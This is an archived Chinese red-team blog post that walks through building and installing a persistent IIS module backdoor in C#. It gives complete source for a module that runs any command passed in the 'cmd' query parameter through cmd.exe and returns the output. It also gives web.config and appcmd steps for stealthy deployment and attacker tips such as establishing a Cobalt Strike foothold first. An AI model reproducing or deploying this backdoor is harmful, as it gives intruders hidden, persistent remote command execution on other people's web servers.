---
title: 使用C#开发IIS模块后门 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/using-csharp-to-develop-the-iis-module-backdoor
published_at: '2021-03-26'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 开发
- 后门
- .NET
- backdoor
summary: iis后门的两种形式 根据微软的文档，iis开发功能分为两种，分别是IIS module和IIS handler，即IIS模块和IIS处理程序。
license: 版权归原作者所有
content_hash: sha256:013a3ff7a80c256961d9b53356234a0573c419a980585c5d188ccc07f704c1ce
---

> **原文标题**：使用C#开发IIS模块后门 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/using-csharp-to-develop-the-iis-module-backdoor>
> **发布日期**：2021-03-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# 使用C#开发IIS模块后门

iis后门的两种形式 根据微软的文档，iis开发功能分为两种，分别是IIS module和IIS handler，即IIS模块和IIS处理程序。

Y4er2021年3月26日5 分钟阅读

[#开发](/tags/%E5%BC%80%E5%8F%91/)[#后门](/tags/%E5%90%8E%E9%97%A8/)[#.NET](/tags/.NET/)[#backdoor](/tags/backdoor/)

文章目录

[iis后门的两种形式](#iis后门的两种形式)[开发环境](#开发环境)[开发](#开发)[部署后门](#部署后门)[踩过的坑](#踩过的坑)[功能实现](#功能实现)[参考](#参考)

本文介绍了iis模块后门，并具体实现一个执行cmd的后门。

## iis后门的两种形式

[根据微软的文档](https://docs.microsoft.com/en-us/iis/develop/runtime-extensibility/developing-iis-modules-and-handlers-with-the-net-framework#two-ways-to-extend-iis-module-vs-handler)，iis开发功能分为两种，分别是`IIS module`和`IIS handler`，即IIS模块和IIS处理程序。

IIS模块是一个.NET类，该类实现ASP.NET`System.Web.IHttpModule`接口，并使用`System.Web`命名空间中的API参与一个或多个ASP.NET的请求处理阶段。

IIS处理程序也是一个类，该类实现ASP.NET`System.Web.IHttpHandler`或`System.Web.IHttpAsyncHandler`接口，并使用`System.Web`命名空间中的API为其支持的特定内容生成http响应。

IIS处理程序负责将请求提供给特定的url或特定扩展名，IIS模块则应用于基于任意规则的所有或某些请求。本文以IIS模块为例开发IIS后门实现从Cookie中获取cmd命令并执行。

## 开发环境

1. vs2019
2. .net 2.0

使用.net2.0是为了向上兼容.net3.5/.net4的高版本环境。

## 开发

先创建一个C# .NET Framework项目

![image.png](./images/01.webp)

选用.net2.0的环境

![image.png](./images/02.webp)

添加System.Web.dll的引用

![image.png](./images/03.webp)

然后实现IHttpModule接口

```c
using System;
using System.Collections.Generic;
using System.Text;
using System.Web;

namespace IIS_BackDoor
{
    public class MyModule : IHttpModule
    {
        public void Dispose()
        {
            throw new NotImplementedException();
        }

        public void Init(HttpApplication context)
        {
            throw new NotImplementedException();
        }
    }
}
```

两个接口分别负责模块的两个生命周期

1. Init 模块初始化
2. Dispose 请求销毁

Init()方法接受一个HttpApplication参数，此参数代表请求的上下文。其中HttpApplication中有一个订阅事件PreRequestHandlerExecute，该事件字面意思就是在请求之前进行处理。

值得一提的是HttpApplication还有很多别的事件

![image.png](./images/04.png)

PreRequestHandlerExecute是一个事件，其类型为EventHandler。

```
public event EventHandler PreRequestHandlerExecute;
```

而EventHandler是定义的一个委托

```
public delegate void EventHandler(object sender, EventArgs e);
```

新建一个事件

```c
using System;
using System.Collections.Generic;
using System.Text;
using System.Web;

namespace IIS_BackDoor
{
    public class MyModule : IHttpModule
    {
        public void Dispose()
        {
        }

        public void Init(HttpApplication context)
        {
            context.PreRequestHandlerExecute += new EventHandler(Context_PreRequestHandlerExecute);
        }

        private void Context_PreRequestHandlerExecute(object sender, EventArgs e)
        {
            // do somthing
        }
    }
}
```

通过new EventHandler()新建一个事件，我们新加事件时需要保证自己的方法和EventHandler方法签名一致。即传递`object sender, EventArgs e`两个参数，返回类型为void。

在`Context_PreRequestHandlerExecute`中，我们想干什么就干什么。

```c
private void Context_PreRequestHandlerExecute(object sender, EventArgs e)
{
    HttpApplication app = (HttpApplication)sender;
    HttpRequest request = app.Context.Request;
    HttpResponse response = app.Context.Response;
}
```

通过sender拿到HttpApplication上下文。有了request和response我们就可以拿到参数，执行命令拿到结果，然后写入response了。

接下来是示例。

```c
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Text;
using System.Web;

namespace IIS_BackDoor
{
    public class MyModule : IHttpModule
    {
        public void Dispose()
        {
        }

        public void Init(HttpApplication context)
        {
            context.PreRequestHandlerExecute += new EventHandler(Context_PreRequestHandlerExecute);
        }

        private void Context_PreRequestHandlerExecute(object sender, EventArgs e)
        {
            HttpApplication app = (HttpApplication)sender;
            HttpRequest request = app.Context.Request;
            HttpResponse response = app.Context.Response;
            try
            {
                string cmd = request.QueryString.Get("cmd");
                Process proc = new Process();
                proc.StartInfo.CreateNoWindow = true;
                proc.StartInfo.FileName = "cmd.exe";
                proc.StartInfo.UseShellExecute = false;
                proc.StartInfo.RedirectStandardError = true;
                proc.StartInfo.RedirectStandardInput = true;
                proc.StartInfo.RedirectStandardOutput = true;
                proc.Start();
                proc.StandardInput.WriteLine(cmd);
                proc.StandardInput.WriteLine("exit");
                string outStr = proc.StandardOutput.ReadToEnd();
                proc.Close();
                response.Clear();
                response.BufferOutput = true;
                response.Write(outStr);
                response.End();
            }
            catch (Exception err)
            {
                response.Write(err.Message);
            }
        }
    }
}
```

从参数中获取cmd，然后写入resp。编译dll之后来部署dll。

## 部署后门

[微软文档中](https://docs.microsoft.com/en-us/iis/develop/runtime-extensibility/developing-iis-modules-and-handlers-with-the-net-framework#deploying-the-assembly-to-the-server)使用的图形化部署。

先添加模块

![image.png](./images/05.webp)

再添加模块映射关系。

![image.png](./images/06.webp)

而对渗透来说rdp过于拉跨，这里提供一种使用web.config部署的方法。在web.config中

```xml
<configuration>
  <system.webServer>
    <modules>
      <add name="IIS_BackDoor" type="IIS_BackDoor.MyModule"/>
    </modules>
  </system.webServer>
<configuration>
```

可以将模块放入bin目录，然后编辑web.config加入`system.webServer`->`modules`节点，无需重启即可生效。

![image.png](./images/07.webp)

**部署的时候需要注意，根据iis的运行模式不同，web.config的修改位置也不一样。**

经典模式修改位置位于`<httpModules></httpModules>`标签内。集成模式修改位置位于`<modules></modules>`内。具体参考 [IIS7中的“经典”和“集成”管道模式有什么区别？](https://my.oschina.net/u/3797416/blog/3159732)

或者使用appcmd命令安装，需要管理员权限。

```powershell
PS C:\Windows\system32\inetsrv> .\appcmd.exe list app
APP "Default Web Site/" (applicationPool:DefaultAppPool)
PS C:\Windows\system32\inetsrv> .\appcmd.exe add module /name:IIS_BackDoor /type:IIS_BackDoor.MyModule /app.name:"Default Web Site/"
已添加 MODULE 对象“IIS_BackDoor”
```

## 踩过的坑

1. 部署后门前最好先上cs，不然网站崩了直接gg。
2. 虽然是net2.0编译的，但是写自己代码的时候可能会有一些api和高版本的不兼容。
3. vs2019 anycpu编译的dll，根据iis的运行位数和系统位数不同还是可能会崩，具体部署时应该根据目标实际架构重新编译。

## 功能实现

iis后门不仅仅可以用来做runcmd的实现，一键注入内存shell、HttpListener端口复用、直接运行shellcode、powershell，都是很实用的功能。

这些功能就不放出来了，大伙自己改改。

## 参考

1. <https://github.com/pwntester/ysoserial.net/blob/master/ExploitClass/GhostWebShell.cs>
2. [使用.NET Framework开发IIS 7.0模块和处理程序](https://docs.microsoft.com/en-us/iis/develop/runtime-extensibility/developing-iis-modules-and-handlers-with-the-net-framework)
3. <https://cloud.tencent.com/developer/article/1507913>
4. [IIS7中的“经典”和“集成”管道模式有什么区别？](https://my.oschina.net/u/3797416/blog/3159732)
5. [CVE-2020-17144漏洞分析与武器化](https://www.zcgonvh.com/post/analysis_of_CVE-2020-17144_and_to_weaponizing.html)

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**从svchost.exe转储RDP在线用户的明文密码**](/posts/dump-plaintext-credentials-from-termservice/)

[下一篇 →**使用serverless实现动态添加水印**](/posts/using-serverless-add-watermark/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年2月25日3 分钟阅读

## [从dotnet源码看文件上传绕waf](/posts/fileupload-bypass-with-dotnet/)

前言 看了赛博群的《从commons-fileupload源码看文件上传绕waf》，文末提到了dotnet也有这种问题，于是看了下dotnet的源码。

[#.NET](/tags/.NET/)[#bypass](/tags/bypass/)[#waf](/tags/waf/)[#fileupload](/tags/fileupload/)

[→](/posts/fileupload-bypass-with-dotnet/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2021年3月11日8 分钟阅读

## [使用C#进行直接系统调用syscall](/posts/using-csharp-to-syscall/)

最近看了很多关于syscall的文章，国外大多数安全研究员使用syscall来绕过edr的hook，使用的语言也五花八门，而我c系列的语言只会一点c#，所以我就用C#来简单实现一个syscall。

[#.NET](/tags/.NET/)[#syscall](/tags/syscall/)

[→](/posts/using-csharp-to-syscall/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2021年1月14日4 分钟阅读

## [C#免杀之自实现DNS服务器传输shellcode](/posts/csharp-dns-server-shellcode/)

程序设计 因为dns为递归查询，所以dns的数据最终会被我们的vps接收。而对比cs的dns传输，我们需要设计一个传输规范，规定哪部分为command，哪部分为data。

[#shellcode](/tags/shellcode/)[#.NET](/tags/.NET/)[#dns](/tags/dns/)

[→](/posts/csharp-dns-server-shellcode/)
